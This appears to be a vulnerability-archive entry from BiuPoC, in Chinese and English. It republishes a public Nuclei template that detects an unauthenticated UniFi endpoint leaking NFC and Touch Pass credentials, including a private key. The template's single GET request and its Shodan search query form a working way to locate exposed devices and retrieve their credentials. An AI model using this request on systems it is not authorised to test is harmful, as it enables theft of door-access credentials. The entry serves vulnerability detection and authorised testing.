---
title: 'unifi-nfc-credentials: UniFi - NFC Credentials'
cve: ''
severity: 高危
type: ''
vendor: ubiquiti
product: UniFi
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-nfc-credentials.yaml
biupoc_url: https://poc.biu.life/ti/sZ63B0vb2WI29vv1frccmhwunbJX54wK8dyXZD0dK5KMYwLW-bJnT-siW_Ja8_VvzrDd0wXH9JnStKK_S74
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-nfc-credentials.yaml
- https://pentest-tools.com/vulnerabilities-exploits/unifi-nfc-credentials_28112
- https://s4e.io/tools/unifi-nfc-credentials-exposure-scanner
- https://help.ui.com/hc/en-us/articles/29027025185175-Configuring-NFC-Cards-in-UniFi-Access
- https://community.ui.com/questions/55c289d7-d710-445c-91d7-e66651128438
- https://ui.com/door-access/touch-pass
- https://ui.com/door-access/readers
- https://help.ui.com/hc/en-us/articles/27130425853079-Configuring-Touch-Pass-in-UniFi-Access
- https://www.reddit.com/r/Ubiquiti/comments/1huarpq/why_you_should_never_use_a_random_nfc_tag_with/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
---

# unifi-nfc-credentials: UniFi - NFC Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sZ63B0vb2WI29vv1frccmhwunbJX54wK8dyXZD0dK5KMYwLW-bJnT-siW_Ja8_VvzrDd0wXH9JnStKK_S74) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UniFi
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

An unauthenticated GET to /api/v1/user_assets/touch_pass/keys returns JSON containing live credential material (PEM private key, Apple NFC/express key values, terminal type, TTL, google_pass_auth_key block, version identifiers) over a publicly reachable port — allowing theft and immediate misuse of mobile/NFC access credentials.

## PoC

```yaml
id: unifi-nfc-credentials

info:
  name: UniFi - NFC Credentials
  author: DhiyaneshDk
  severity: high
  description: |
    An unauthenticated GET to /api/v1/user_assets/touch_pass/keys returns JSON containing live credential material (PEM private key, Apple NFC/express key values, terminal type, TTL, google_pass_auth_key block, version identifiers) over a publicly reachable port — allowing theft and immediate misuse of mobile/NFC access credentials.
  reference:
    - https://www.catchify.sa/post/cve-2025-52665-rce-in-unifi-os-25-000
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"UniFi Dream Machine SE"
  tags: unifi,unauth,vuln

http:
  - raw:
      - |
        @Host: {{Host}}:9780
        GET /api/v1/user_assets/touch_pass/keys HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_any(body,"google_pass_auth_key","apple_nfc")'
          - 'contains(content_type, "application/json")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a004730450221008c19b1dbfb599f44dbdcc90045723d51454bceb891a55c21e09282cc2e9768c4022008c3251b8090ddd60547cf617522c9b5926c284b784e3131d47edf73088531c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unifi-nfc-credentials-unifi-nfc-credentials.yaml`](../../pocs/2025/2025_unifi-nfc-credentials-unifi-nfc-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-nfc-credentials.yaml
- https://pentest-tools.com/vulnerabilities-exploits/unifi-nfc-credentials_28112
- https://s4e.io/tools/unifi-nfc-credentials-exposure-scanner
- https://help.ui.com/hc/en-us/articles/29027025185175-Configuring-NFC-Cards-in-UniFi-Access
- https://community.ui.com/questions/55c289d7-d710-445c-91d7-e66651128438
- https://ui.com/door-access/touch-pass
- https://ui.com/door-access/readers
- https://help.ui.com/hc/en-us/articles/27130425853079-Configuring-Touch-Pass-in-UniFi-Access
- https://www.reddit.com/r/Ubiquiti/comments/1huarpq/why_you_should_never_use_a_random_nfc_tag_with/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
